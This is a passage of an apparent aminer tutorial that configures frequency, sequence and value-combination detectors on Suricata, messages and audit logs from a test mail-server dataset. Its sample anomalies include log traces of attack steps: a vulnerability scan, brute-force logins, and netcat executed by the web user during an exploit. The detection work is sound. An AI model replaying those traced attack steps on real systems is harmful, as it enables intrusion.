Alerts that occur in logs are not necessarily linked to attacks. In particular, misconfigurations or otherwise unusual user behavior may be reported as anomalies, but considered as perfectly normal by administrators. Accordingly, alerts can be processed by the aminer just as any other log line - through parsing and subsequent analysis of values. In the following, the number of alerts occurring within a certain time window is considered as an indicator for strange system behavior. As mentioned before, a certain "baseline" of occurring alerts can be considered normal if it occurs consistently over time. However, a sudden increase of alerts is clearly a sign that something changed in the system, and should thus be reported by the aminer.   

### Try it out: Split suricata event logs into training and test files

Use the following command to split the suricata event logs into two files. This generates the training file ``eve_00`` and the test file ``eve_01`` with 306764 lines.

```
cd /home/ubuntu/data/mail.cup.com/suricata
split -d -l 625925 eve.json eve_
```

### Try it out: Run aminer on suricata event logs with the frequency detector

Make sure that path to the input file points to ``eve_00`` that was just created before. To parse suricata event logs, a predefined parser is provided together with the aminer. To load the ``SuricataEventParsingModel``, add the following code to the parser section of the ``config.yml``.

```yaml
Parser:
  - id: 'suricataEventModel'
    type: SuricataEventParsingModel
    name: 'suricataEvent'
    args: 'suricataEvent'

  - id: 'startModel'
    start: True
    type: SequenceModelElement
    name: 'parser'
    args: 
      - suricataEventModel
```

The following code adds the ``EventFrequencyDetector`` to the aminer pipeline. The detector is configured to monitor the frequencies of source IP addresses (parameter ``paths`` points to the corresponding parser path), i.e., it adds up all occurrences of each IP address within a time window and checks whether the resulting sums are constant over time. The idea behind this is that different IP addresses may be responsible for different amounts of alerts, and monitoring each of them separately allows more precise detection and further immediately shows the analyst which IP address is connected to an anomaly if on of the monitored sums is suspiciously high or low. Note that it would also be possible to use more than a single path here - in this case, the combined occurrences of values would be monitored and counted. If no paths are provided, the aminer counts the number of occurring events, i.e., the number of logs corresponding to particular sets of parser paths. 

Since user behavior is relatively unstable over the day (there is usually more activity during the day than the night), the size of the time window is selected to be 86400 seconds (24 hours) so that any daily patterns are evened out. The confidence factor is set to the relatively low value of 0.01 so that only strong anomalies are reported and any fluctuations caused by normal user behavior (i.e., false positives) are less likely to result in anomalies. More precisely, the observed frequencies of values needs to be 1 / 0.01 = 100 times smaller or larger than the expected frequencies to trigger anomalies. More information on the detection technique of the frequency detector can be found in the [HowTo: FrequencyDetector](https://github.com/ait-aecid/logdata-anomaly-miner/wiki/HowTo-Create-your-own-FrequencyDetector)).

```yaml
Analysis:
  - type: 'EventFrequencyDetector'
    paths:
            - '/parser/model/event_type/alert/conn/ip/ipv4/src_ip'
    window_size: 86400
    confidence_factor: 0.01
    learn_mode: True
```

The ParserCount should also be adapted as follows so that the number of parsed lines from the suricata event logs is correctly displayed.

```yaml
  - type: 'ParserCount'
    paths: 
      - '/parser/model/event_type_str'
```

Then, run the aminer and wait until all lines have been processed, i.e., the number of currently processed lines reported by the ParserCount reaches 0. Stop the aminer so that all models are persisted and then check the occurrence sums learned by the frequency detector with the command ``cat /var/lib/aminer/EventFrequencyDetector/Default``. The result is as follows:

```
[[["string:3232238270"], 21], [["string:3232238318"], 5]]
```

This means that in the last time window, two different IP addresses (stored in decimal notation) were observed causing alerts: IP 192.168.10.190 occurred with 21 alerts and IP 192.168.10.238 occurred with 5 alerts. Now, switch the input log file to ``eve_01`` and set the ``learn_mode`` of the frequency detector to ``False`` before starting the aminer again. Ignore the anomalies reported by the unparsed detector and look out for anomalies from the frequency detector, which should look as follows.

```
{
  "AnalysisComponent": {
    "AnalysisComponentIdentifier": 3,
    "AnalysisComponentType": "EventFrequencyDetector",
    "AnalysisComponentName": "EventFrequencyDetector3",
    "Message": "Frequency anomaly detected",
    "PersistenceFileName": "Default",
    "AffectedLogAtomPaths": [
      "/parser/model/event_type/alert/conn/ip/ipv4/src_ip"
    ],
    "AffectedLogAtomValues": [
      "3232238318"
    ]
  },
  "FrequencyData": {
    "ExpectedLogAtomValuesFrequency": 5,
    "LogAtomValuesFrequency": 6431,
    "ConfidenceFactor": 0.01,
    "Confidence": 0.9992225159384233
  },
  "LogData": {
    "RawLogData": [
      "{\"timestamp\":\"2020-03-05T08:28:49.752121+0000\",\"flow_id\":6836384253615,\"in_iface\":\"eth0\",\"event_type\":\"alert\",\"src_ip\":\"192.168.10.190\",\"src_port\":49130,\"dest_ip\":\"192.168.10.154\",\"dest_port\":80,\"proto\":\"TCP\",\"tx_id\":0,\"alert\":{\"action\":\"allowed\",\"gid\":1,\"signature_id\":2012887,\"rev\":3,\"signature\":\"ET POLICY Http Client Body contains pass= in cleartext\",\"category\":\"Potential Corporate Privacy Violation\",\"severity\":1},\"http\":{\"hostname\":\"mail.cup.com\",\"url\":\"\\/login.php\",\"http_user_agent\":\"Mozilla\\/5.0 (X11; Ubuntu; Linux x86_64; rv:73.0) Gecko\\/20100101 Firefox\\/73.0\",\"http_content_type\":\"text\\/html\",\"http_refer\":\"http:\\/\\/mail.cup.com\\/login.php\",\"http_method\":\"POST\",\"protocol\":\"HTTP\\/1.1\",\"status\":302,\"redirect\":\"\\/services\\/portal\\/\",\"length\":20}}"
    ],
    "Timestamps": [
      1583396929.75
    ],
    "DetectionTimestamp": 1616658696.46,
    "LogLinesCount": 1
  }
}
```

The anomaly shows that IP address 192.168.10.238 (denoted in decimal notation as 3232238318 in the field AffectedLogAtomValues) occurred 6431 times in the monitored time window, largely exceeding the expected amount of 5 occurrences and also the limit for reporting, 5 * 100 = 500 occurrences. Since this deviation is relatively large, the computed confidence of the anomaly is also relatively high around 0.999. The high increase of alerts is caused by the vulnerability scan that generates a large number of suspicious lines within a short period of time. While alerts occur regularly, this burst of alerts is particularly suspicious and thus correctly detected an anomaly. However, it is important to point out that this is just an exemplary use of the frequency detector - all values or value combinations that occur with regular frequencies are well suited to be monitored with this detector. In addition, it is also possible to monitor the occurrence frequencies of events rather than values by omitting the ``paths`` parameter. Working with events rather than values is demonstrated in the following section.

## Messages log file

The messages log file contains diverse events, including error messages, information on sent mails between users, login and logout events, etc. A closer look shows that some of the messages appear in particular constellations: A user logging in usually two consecutive events by the horde and imp service, error messages usually occur in specific batches, and so on. Even though some of these events are sometimes interleaving, it is possible to learn the sequences of event occurrences and use this information for anomaly detection. In this section, the sequence detector is used for this purpose.

### Try it out: Split messages log file into training and test files

First, generate a training and test file using the following commands. The training file is named ``messages_00`` and the test file is named ``messages_01``, comprising 11299 lines. 

```
cd /home/ubuntu/data/mail.cup.com
split -d -l 22968 messages messages_
```

## Try it out: Run aminer on messages log file with the sequence detector

Messages are logged in the same syntax as syslog. Accordingly, the ``SyslogParsingModel`` that comes predefined with the aminer can be used for parsing. Add the model as follows and make sure that the path to the input file is correctly set to the location of ``messages_00``.

```yaml
Parser:
  - id: 'syslogModel'
    type: SyslogParsingModel
    name: 'syslog'
    args: 'syslog'

  - id: 'startModel'
    start: True
    type: SequenceModelElement
    name: 'parser'
    args: 
      - syslogModel
```

Then, add the sequence detector as follows. Note that the length of the sequences to be learned is set to 3, which means that the event types of 3 consecutive messages are analyzed. In case that these 3 types have not been observed before in that order, the learned model is adapted or anomalies are reported. For for information on the sequence detector, check out the [HowTo: SequenceDetector](https://github.com/ait-aecid/logdata-anomaly-miner/wiki/HowTo-Create-your-own-SequenceDetector)).

```yaml
Analysis:
  - type: 'EventSequenceDetector'
    seq_len: 3
    learn_mode: True
```

As before, add the following path to the parser count component to see the number of processed lines from the messages log file.

```yaml
- type: 'ParserCount'
  paths: 
    - '/parser/model/host'
```

Then, run the aminer and wait until all lines are processed. During training, the aminer should already report a number of anomalies from the sequence detector. The reason for this is that in the beginning, no sequences are known and every newly observed sequence triggers an anomaly when being added to the learned model. After some time, the number of reported anomalies should stabilize and fewer anomalies should be reported. Once the training phase is complete, switch to the ``messages_01`` input file and set the ``learn_mode`` of the sequence detector to ``False``. Run the aminer again and review the generated anomalies. Some false positives are generated, which can be explained by the fact that the generation of these messages is not fully deterministic, and the training phase thus does not cover all possible sequences that can occur during normal behavior. However, the most anomalies are generated around 19:15-19:30 and correspond to certain steps of the attack. For example, consider the following anomaly.

```
{
  "AnalysisComponent": {
    "AnalysisComponentIdentifier": 3,
    "AnalysisComponentType": "EventSequenceDetector",
    "AnalysisComponentName": "EventSequenceDetector3",
    "Message": "New sequence detected",
    "PersistenceFileName": "Default",
    "AffectedLogAtomPaths": [
      [
        "/parser",
        "/parser/model",
        "/parser/model/time",
        "/parser/model/sp1",
        "/parser/model/host",
        "/parser/model/service/horde",
        "/parser/model/service/horde/horde_str",
        "/parser/model/service/horde/horde/imp",
        "/parser/model/service/horde/to_str",
        "/parser/model/service/horde/pid",
        "/parser/model/service/horde/line_str",
        "/parser/model/service/horde/line",
        "/parser/model/service/horde/of_str",
        "/parser/model/service/horde/path",
        "/parser/model/service/horde/brack_str",
        "/parser/model/service/horde/horde/imp/succ_str",
        "/parser/model/service/horde/horde/imp/imp/auth_failed",
        "/parser/model/service/horde/horde/imp/imp/auth_failed/auth_failed_str"
      ],
      [
        "/parser",
        "/parser/model",
        "/parser/model/time",
        "/parser/model/sp1",
        "/parser/model/host",
        "/parser/model/service/horde",
        "/parser/model/service/horde/horde_str",
        "/parser/model/service/horde/horde/imp",
        "/parser/model/service/horde/to_str",
        "/parser/model/service/horde/pid",
        "/parser/model/service/horde/line_str",
        "/parser/model/service/horde/line",
        "/parser/model/service/horde/of_str",
        "/parser/model/service/horde/path",
        "/parser/model/service/horde/brack_str",
        "/parser/model/service/horde/horde/imp/succ_str",
        "/parser/model/service/horde/horde/imp/imp/login_failed",
        "/parser/model/service/horde/horde/imp/imp/login_failed/succ_str",
        "/parser/model/service/horde/horde/imp/imp/login_failed/user",
        "/parser/model/service/horde/horde/imp/imp/login_failed/brack_str1",
        "/parser/model/service/horde/horde/imp/imp/login_failed/ip",
        "/parser/model/service/horde/horde/imp/imp/login_failed/to_str",
        "/parser/model/service/horde/horde/imp/imp/login_failed/imap_addr",
        "/parser/model/service/horde/horde/imp/imp/login_failed/brack_str2"
      ],
      [
        "/parser",
        "/parser/model",
        "/parser/model/time",
        "/parser/model/sp1",
        "/parser/model/host",
        "/parser/model/service/horde",
        "/parser/model/service/horde/horde_str",
        "/parser/model/service/horde/horde/imp",
        "/parser/model/service/horde/to_str",
        "/parser/model/service/horde/pid",
        "/parser/model/service/horde/line_str",
        "/parser/model/service/horde/line",
        "/parser/model/service/horde/of_str",
        "/parser/model/service/horde/path",
        "/parser/model/service/horde/brack_str",
        "/parser/model/service/horde/horde/imp/succ_str",
        "/parser/model/service/horde/horde/imp/imp/auth_failed",
        "/parser/model/service/horde/horde/imp/imp/auth_failed/auth_failed_str"
      ]
    ]
  },
  "LogData": {
    "RawLogData": [
      "Mar  4 19:27:08 mail HORDE: [imp] [login] Authentication failed. [pid 6742 on line 730 of \"/var/www/mail.cup.com/imp/lib/Imap.php\"]"
    ],
    "Timestamps": [
      1583350028
    ],
    "DetectionTimestamp": 1616596765.5,
    "LogLinesCount": 1
  }
}
```

The ``AffectedLogAtomPaths`` show that the involved event types all correspond to authentication failures and failed login events. Since login failures are rather uncommon, this sequence of back-to-back failed login attempts never occurred in the training phase. However, the brute-force login attack step caused several login failures within a short period of time and thus generated this new sequence, which was correctly detected by the sequence detector. 

Note that in addition to analyzing event type sequences, it is also possible to analyze sequences of values or value combinations. Just as for the frequency detector, this depends on the presence of the ``paths`` parameter of the sequence detector configuration. This is more thoroughly demonstrated in the [HowTo: SequenceDetector](https://github.com/ait-aecid/logdata-anomaly-miner/wiki/HowTo-Create-your-own-SequenceDetector)).

## Audit logs

The Audit logs, produced by the Audit daemon auditd, contain a high number of categorical values structured as key-value pairs. A closer investigation of the log lines shows that most of the occurrences of these values are highly dependent on each other, i.e., there are groups of values that frequently occur together. Log events with such a structure and behavior are usually promising candidates for value combination detection. When determining the parser paths to be monitored, it is important to (i) only select paths where values have some kind of dependency or relationship to each other, (ii) no random or continuously changing values are selected, e.g., process IDs (``pid`` in Audit logs), because they do not provide any benefit for detection and yield many false positives, and (iii) avoid paths with extremely large numbers of possible values, e.g., function parameters (``a1``, ``a2``, ``a3``, etc. in Audit logs), because they result in extremely large persistency sizes. In the following, the combination of syscall type (``syscall``), user ID (``uid``), and command information (``comm`` and ``exe``) are selected, because as a group they provide the information which entity executed a particular action and how it was handled by the system.

### Try it out: Split Audit logs into training and test files
Note that due to their large size, the Audit logs are zip-archived in the AIT-LDSv1.1 and first have to be extracted manually. After extraction, generate a training and test file by using the following commands:
```
cd /home/ubuntu/data/mail.cup.com/audit
split -d -l 81934700 audit.log audit_
```

This generates the training file ``audit_00`` and the test file ``audit_01`` with 41.694.466 lines. Note that Audit log files are extremely large and thus all operations on that data, including running the aminer, take considerably more time than for other data sets.


## Try it out: Run aminer on Audit logs with combo detector
Open the configuration and set the correct input file path pointing to the ``audit_00`` file. Similar to the exim mainlog, it is necessary to append an appropriate parsing model to the configuration so that audit logs can be parsed. In particular, add the ``AuditdParsingModel`` with the following code:

```yaml
Parser:
  - id: 'apacheAccessModel'
    type: ApacheAccessParsingModel
    name: 'apacheAccess'
    args: 'apacheAccess'

  - id: 'eximModel'
    type: EximParsingModel
    name: 'exim'
    args: 'exim'

  - id: 'auditModel'
    type: AuditdParsingModel
    name: 'audit'
    args: 'audit'
    
  - id: 'START'
    start: True
    type: FirstMatchModelElement
    name: 'parser'
    args:
      - apacheAccessModel
      - eximModel
      - auditModel
```

Then add the combination detector to the list of analysis components as follows:
```yaml
Analysis:
  - type: 'NewMatchPathValueComboDetector'
    paths:
      - '/parser/model/type/syscall/syscall'
      - '/parser/model/type/syscall/uid'
      - '/parser/model/type/syscall/comm'
      - '/parser/model/type/syscall/exe'
    learn_mode: True
    persistence_id: 'audit_syscall_uid_comm_exe'
    output_logline: False
    allow_missing_values: False
```

Note that the ``learn_mode`` parameter is set to ``True``. It is not necessary to comment out or delete the other existing detectors, unless other input files additional to the Audit logs are used and the output should not be affected by them. Just as for the Exim parsing model, add the Audit parsing model of type ``AuditdParsingModel`` to the configuration and also append it to the root node. The parser count analysis component should also be extended to show the number of parsed lines from the Audit files. To do this, add the following path.
```yaml
- type: 'ParserCount'
  paths: 
    - '/parser/model/type_str' # Audit
```

Start the aminer and wait until the training logs have been parsed. Then, open the persistency of the combo detector to review the learned combinations. 
```
sudo vim /var/lib/aminer/NewMatchPathValueComboDetector/audit_syscall_uid_comm_exe
```

A short selection of all learned value combinations is shown in the following:
```
[1, "bytes:0", "bytes:\"apache2\"", "bytes:\"/bin/dash\""],
[2, "bytes:0", "bytes:\"auth\"", "bytes:\"/usr/lib/dovecot/auth\""], 
[42, "bytes:0", "bytes:\"(md.daily)\"", "bytes:\"/lib/systemd/systemd\""], 
[42, "bytes:0", "bytes:\"cron\"", "bytes:\"/usr/sbin/cron\""],
[59, "bytes:0", "bytes:\"sh\"", "bytes:\"/bin/dash\""]
```

For the detection, change the input file path to the test file ``audit_01``, set the ``learn_mode`` parameter of the ``NewMatchPathValueComboDetector`` for audit data to ``False``, and restart the aminer. Many anomalies should be detected, including the following:
```
"AffectedLogAtomValues": [
  "59",
  "33",
  "\"netcat\"",
  "\"/bin/nc.traditional\""
],
"RawLogData": [
  "type=SYSCALL msg=audit(1583350370.206:45582192): 
    arch=c000003e syscall=59 success=yes exit=0 a0=557558e14468 
    a1=557558158c30 a2=557558e14408 a3=7f53bebf4750 items=2 
    ppid=8773 pid=8774 auid=4294967295 uid=33 gid=33 euid=33 
    suid=33 fsuid=33 egid=33 sgid=33 fsgid=33 tty=(none) 
    ses=4294967295 comm=\"netcat\" exe=\"/bin/nc.traditional\" 
    key=(null)"
]
```
As visible in the ``AffectedLogAtomValues``, this anomaly shows an execution of the ``netcat`` tool by user 33, which is part of the Horde exploit attack step. Since these values did not occur in the training data, the anomaly was raised by the combination detector. However, closer investigation shows that the ``netcat`` command was never executed by any user in the training file, and thus it is also possible to detect the line with a simple value detector monitoring that parser path. However, there also exist cases where only the combination of values is able to correctly differentiate normal and anomalous behavior. For example, consider the following anomaly raised by the combo detector:
```
"AffectedLogAtomValues": [
  "1",
  "0",
  "\"sh\"",
  "\"/bin/dash\""
],
"RawLogData": [
  "type=SYSCALL msg=audit(1583350659.428:45636740): 
    arch=c000003e syscall=1 success=yes exit=17 a0=1 
    a1=5562cb5b3410 a2=11 a3=73 items=0 ppid=8963 pid=8964 
    auid=4294967295 uid=0 gid=113 euid=0 suid=0 fsuid=0 egid=113 
    sgid=113 fsgid=113 tty=(none) ses=4294967295 comm=\"sh\" 
    exe=\"/bin/dash\" key=(null)"
]
```

Note that each of the ``AffectedLogAtomValues`` individually has already been observed in the training log file, as visible in the sample selection of persisted value combinations from before. Nevertheless, the anomaly was raised since these values never occurred together in a line, which correctly discloses an anomaly that is part of the Exim exploit attack step.

This concludes the aminer try-it-out. The final configuration that was incrementally built in this try-it-out is provided in the following.

```yaml
LearnMode: True
AminerUser: 'aminer'
AminerGroup: 'aminer'

LogResourceList:
        #- 'file:///home/ubuntu/data/mail.cup.com-train/daemon.log'
        #- 'file:///home/ubuntu/data/mail.cup.com-train/auth.log'
        #- 'file:///home/ubuntu/data/mail.cup.com-train/suricata/eve.json'
        #- 'file:///home/ubuntu/data/mail.cup.com-train/suricata/fast.log'
        - 'file:///home/ubuntu/data/mail.cup.com-test/apache2/mail.cup.com-access.log'
        #- 'file:///home/ubuntu/data/mail.cup.com-train/apache2/mail.cup.com-error.log'
        #- 'file:///home/ubuntu/data/mail.cup.com-test/exim4/mainlog'
        #- 'file:///home/ubuntu/data/mail.cup.com-train/syslog'
        #- 'file:///home/ubuntu/data/mail.cup.com-test/audit/audit.log'

# Read and store information to be used between multiple invocations
# of aminer in this directory. The directory must only be accessible
# to the 'AminerUser' but not group/world readable. On violation,
# aminer will refuse to start. When undefined, '/var/lib/aminer'
# is used.
# Core.PersistenceDir: '/tmp/lib/aminer'

# Define a target e-mail address to send alerts to. When undefined,
# no e-mail notification hooks are added.
# MailAlerting.TargetAddress: 'root@localhost'

# Sender address of e-mail alerts. When undefined, "sendmail"
# implementation on host will decide, which sender address should
# be used.
# MailAlerting.FromAddress: 'root@localhost'

# Define, which text should be prepended to the standard aminer
# subject. Defaults to "aminer Alerts:"
# MailAlerting.SubjectPrefix: 'aminer Alerts:'

# Define a grace time after startup before aminer will react to
# an event and send the first alert e-mail. Defaults to 0 (any
# event can immediately trigger alerting).
# MailAlerting.AlertGraceTime: 0

# Define how many seconds to wait after a first event triggered
# the alerting procedure before really sending out the e-mail.
# In that timespan, events are collected and will be sent all
# using a single e-mail. Defaults to 10 seconds.
# MailAlerting.EventCollectTime: 10

# Define the minimum time between two alert e-mails in seconds
# to avoid spamming. All events during this timespan are collected
# and sent out with the next report. Defaults to 600 seconds.
# MailAlerting.MinAlertGap: 600

# Define the maximum time between two alert e-mails in seconds.
# When undefined this defaults to "MailAlerting.MinAlertGap".
# Otherwise this will activate an exponential backoff to reduce
# messages during permanent error states by increasing the alert
# gap by 50% when more alert-worthy events were recorded while
# the previous gap time was not yet elapsed.
# MailAlerting.MaxAlertGap: 600

# Define how many events should be included in one alert mail
# at most. This defaults to 1000
# MailAlerting.MaxEventsPerMessage: 1000

# Configure the logline prefix
# LogPrefix: ''

Parser:
        - id: 'auditModel'
          type: AuditdParsingModel
          name: 'audit'
          args: 'audit'

        - id: 'suricataEventModel'
          type: SuricataEventParsingModel
          name: 'suricataEvent'
          args: 'suricataEvent'

        - id: 'syslogModel'
          type: SyslogParsingModel
          name: 'syslog'
          args: 'syslog'

        - id: 'apacheAccessModel'
          type: ApacheAccessParsingModel
          name: 'apacheAccess'
          args: 'apacheAccess'

        - id: 'apacheErrorModel'
          type: ApacheErrorParsingModel
          name: 'apacheError'
          args: 'apacheError'

        - id: 'eximModel'
          type: EximParsingModel
          name: 'exim'
          args: 'exim'

        - id: 'suricataFastModel'
          type: SuricataFastParsingModel
          name: 'suricataFast'
          args: 'suricataFast'

        - id: 'START'
          start: True
          type: FirstMatchModelElement
          name: 'parser'
          args:
            - auditModel
            - suricataEventModel
            - syslogModel
            - apacheAccessModel
            - apacheErrorModel
            - eximModel
            - suricataFastModel

Input:
        multi_source: True
        timestamp_paths: 
          - '/parser/model/time'
          - '/parser/model/type/execve/time'
          - '/parser/model/type/proctitle/time'
          - '/parser/model/type/syscall/time'
          - '/parser/model/type/path/time'
          - '/parser/model/type/login/time'
          - '/parser/model/type/sockaddr/time'
          - '/parser/model/type/unknown/time'
          - '/parser/model/type/cred_refr/time'
          - '/parser/model/type/user_start/time'
          - '/parser/model/type/user_acct/time'
          - '/parser/model/type/user_auth/time'
          - '/parser/model/type/cred_disp/time'
          - '/parser/model/type/service_start/time'
          - '/parser/model/type/service_stop/time'
          - '/parser/model/type/user_end/time'
          - '/parser/model/type/cred_acq/time'
          - '/parser/model/type/user_bprm_fcaps/time'


Analysis:
         - type: 'ParserCount'
           paths:
            - '/parser/model/type_str' # Audit
            - '/parser/model/status_code' # Apache Access
            - '/parser/model/php' # Apache Error
            - '/parser/model/sp' # Exim
            - '/parser/model/event_type_str' # Suricata Event
            - '/parser/model/classification' # Suricata Fast
            - '/parser/model/host' # Syslog
           report_interval: 10

         - type: 'NewMatchPathValueDetector'
           paths: ['/parser/model/status_code']
           persistence_id: 'accesslog_status'
           output_logline: False
           learn_mode: True

         - type: 'NewMatchPathValueComboDetector'
           paths: ['/parser/model/fm/request/method', '/parser/model/combined/combined/user_agent']
           persistence_id: 'accesslog_request_agent'
           output_logline: False
           allow_missing_values: False
           learn_mode: True

         # commented analysis components
         #- type: 'EventCorrelationDetector'
         #  paths: ['/parser/model/fm/request/method', '/parser/model/fm/request/request']
         #  max_observations: 200
         #  hypothesis_max_delta_time: 10.0
         #  hypotheses_eval_delta_time: 28800.0
         #  delta_time_to_discard_hypothesis: 28800.0
         #  p0: 0.95
         #  alpha: 0.05
         #  check_rules_flag: False
         #  persistence_id: 'accesslog_method_request'
         #  learn_mode: True

         #- type: 'NewMatchPathValueComboDetector'
         #  paths: ['/parser/model/type/syscall/syscall', '/parser/model/type/syscall/uid', '/parser/model/type/syscall/comm', '/parser/model/type/syscall/exe']
         #  learn_mode: False
         #  persistence_id: 'audit_syscall_uid_comm_exe'
         #  output_logline: False
         #  allow_missing_values: False

EventHandlers:
        - id: 'stpe'
          json: True # optional default: False
          type: 'StreamPrinterEventHandler'
```


